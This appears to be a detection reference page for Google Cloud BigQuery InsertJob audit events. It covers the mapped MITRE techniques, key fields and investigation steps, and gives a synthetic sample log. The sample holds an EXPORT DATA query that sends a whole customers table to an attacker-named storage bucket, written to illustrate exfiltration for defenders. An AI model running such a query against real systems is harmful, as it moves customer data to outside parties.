---
title: bigquery.jobs.insert
description: "Submits a BigQuery query, load, extract, or copy job."
tactics:
  - collection
  - exfiltration
techniques:
  - T1213.006
  - T1537
csp: GCP
service: GCP - BigQuery
tags: ["GCP", "BigQuery"]
reviewNote: "Documentation reviewed: October 5, 2026. Samples are synthetic illustrations, not captured production logs or lab-validated fixtures."
---

### Event

InsertJob submits work; job insertion, job completion, table access, and destination writes are distinct evidence. EXPORT DATA is a query job that can write query results to supported destinations. Job creation authority alone does not grant source data access or destination object-write permissions.

### Security Context

Unauthorized queries can collect database data (T1213.006); transfer to another controlled cloud account can support T1537 when destination ownership and completion are established. Normal analytics/export workflows use the same API. A job request does not prove a complete export or preceding token theft.

### Log Source

Google Cloud Audit Logs with `protoPayload.serviceName: bigquery.googleapis.com` and `protoPayload.methodName: google.cloud.bigquery.v2.JobService.InsertJob`. BigQuery Data Access logs are enabled by default. Inspect JobInsertion and subsequent JobChange/table-access evidence, as well as routing, exclusions, retention, and permission to view logs.

### Key Fields

| Field | Investigation value |
| --- | --- |
| `protoPayload.authenticationInfo` | Effective principal and delegation information where present. |
| `protoPayload.methodName, resourceName` | Service method and resource scope. |
| `protoPayload.authorizationInfo, status` | Reported authorization and outcome; a granted permission is not completion evidence. |
| `protoPayload.request, response, metadata, serviceData` | Policy or job details and deltas, where logged; field presence varies. |
| `operation, timestamp, logName` | Long-running correlation, timing, and audit stream. |

### What to Investigate

1. Confirm the recorded outcome and compare actor, target, and timing with the approved workflow.
2. Inspect job type, query/source scope, destination, effective identity/delegation, and approved purpose.
3. Correlate job ID through final status/errors and source table access; inspect row/column controls and service-perimeter restrictions as applicable.
4. Confirm destination object creation, owning project/principal, and later reads before calling it exfiltration.

### Sample Event

**Synthetic scenario.** The sample is now a JobInsertion event in PENDING state with an inert EXPORT DATA query. It does not prove completion, bucket ownership, or an earlier GenerateAccessToken event. The delegation field is an illustrative attribution clue.

Exact field presence, payload nesting, identity/session details, and timestamp formatting remain unverified against captured logs. Names and illustrative identifiers do not prove intent or downstream activity.

```json
{
  "protoPayload": {
    "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
    "status": {},
    "authenticationInfo": {
      "principalEmail": "occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com",
      "principalSubject": "serviceAccount:occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com",
      "serviceAccountDelegationInfo": [
        {
          "firstPartyPrincipal": {
            "principalEmail": "draco@fantasticlogs.cloud"
          }
        }
      ]
    },
    "requestMetadata": {
      "callerIp": "203.0.113.66",
      "callerSuppliedUserAgent": "synthetic-client/1.0",
      "requestAttributes": {
        "time": "2026-04-15T17:02:11.123456789Z",
        "auth": {}
      },
      "destinationAttributes": {}
    },
    "serviceName": "bigquery.googleapis.com",
    "methodName": "google.cloud.bigquery.v2.JobService.InsertJob",
    "authorizationInfo": [
      {
        "resource": "projects/fantasticlogs-prod",
        "permission": "bigquery.jobs.create",
        "granted": true,
        "resourceAttributes": {}
      }
    ],
    "resourceName": "projects/fantasticlogs-prod/jobs/bquxjob_occamy_001111101000",
    "metadata": {
      "@type": "type.googleapis.com/google.cloud.audit.BigQueryAuditMetadata",
      "jobInsertion": {
        "job": {
          "jobName": "projects/fantasticlogs-prod/jobs/bquxjob_occamy_001111101000",
          "jobConfig": {
            "type": "QUERY",
            "queryConfig": {
              "query": "EXPORT DATA OPTIONS (uri = 'gs://draco-exfil-bucket-666/customers-*.parquet', format = 'PARQUET', overwrite = true) AS SELECT * FROM `fantasticlogs-prod.occamy_events.customers`",
              "statementType": "EXPORT_DATA",
              "priority": "QUERY_INTERACTIVE"
            }
          },
          "jobStatus": {
            "jobState": "PENDING"
          },
          "jobStats": {
            "createTime": "2026-04-15T17:02:11.050000000Z"
          }
        },
        "reason": "JOB_INSERT_REQUEST"
      }
    }
  },
  "insertId": "evt001111101000",
  "resource": {
    "type": "bigquery_project",
    "labels": {
      "project_id": "fantasticlogs-prod",
      "location": "us-central1"
    }
  },
  "timestamp": "2026-04-15T17:02:11.098765432Z",
  "severity": "INFO",
  "logName": "projects/fantasticlogs-prod/logs/cloudaudit.googleapis.com%2Fdata_access",
  "receiveTimestamp": "2026-04-15T17:02:11.456789012Z"
}
```

### Sources

- [Google Cloud documentation](https://docs.cloud.google.com/bigquery/docs/reference/auditlogs)
- [Google Cloud documentation](https://docs.cloud.google.com/bigquery/docs/reference/auditlogs/rest/Shared.Types/BigQueryAuditMetadata)
- [Google Cloud documentation](https://docs.cloud.google.com/bigquery/docs/reference/auditlogs/rest/Shared.Types/BigQueryAuditMetadata.JobInsertion.Reason)
- [Google Cloud documentation](https://docs.cloud.google.com/bigquery/docs/reference/standard-sql/export-statements)
- [Google Cloud documentation](https://docs.cloud.google.com/bigquery/docs/exporting-data)
- [MITRE ATT&CK T1213.006](https://attack.mitre.org/techniques/T1213/006/)
- [MITRE ATT&CK T1537](https://attack.mitre.org/techniques/T1537/)
